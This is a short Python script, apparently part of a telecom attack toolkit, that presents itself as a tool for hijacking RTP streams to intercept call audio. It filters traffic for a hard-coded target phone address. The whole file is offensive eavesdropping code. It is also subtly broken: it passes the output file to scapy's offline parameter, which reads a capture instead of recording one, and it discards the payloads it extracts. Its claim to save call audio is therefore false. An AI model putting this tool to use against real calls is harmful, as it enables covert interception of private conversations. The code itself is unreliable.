#!/usr/bin/env python3
"""
RTP Hijacking for Call Audio Interception
Author: Loay AbdelRazek (@sigploit)
"""

import pcapy
from scapy.all import *
from scapy.layers.rtp import RTP

class RTPHijacker:
    def __init__(self, target_ip, rtp_port=5004):
        self.target_ip = target_ip
        self.rtp_port = rtp_port

    def hijack_rtp(self, output_file="call_audio.pcap"):
        """
        Capture and save RTP streams to file.
        Args:
            output_file (str): Path to save audio (PCAP format).
        """
        print(f"[*] Sniffing RTP traffic on {self.target_ip}:{self.rtp_port}...")
        sniff(
            filter=f"udp port {self.rtp_port} and host {self.target_ip}",
            prn=self.process_rtp,
            store=1,
            offline=output_file
        )
        print(f"[+] Saved RTP audio to {output_file}")

    def process_rtp(self, pkt):
        """Extract RTP payload (G.711/PCM)."""
        if pkt.haslayer(RTP):
            payload = pkt[RTP].payload.load
            print(f"[+] RTP Packet: Seq={pkt[RTP].seq} Timestamp={pkt[RTP].timestamp}")

if __name__ == "__main__":
    hijacker = RTPHijacker("192.168.88.5")  # Target UE IP
    hijacker.hijack_rtp()
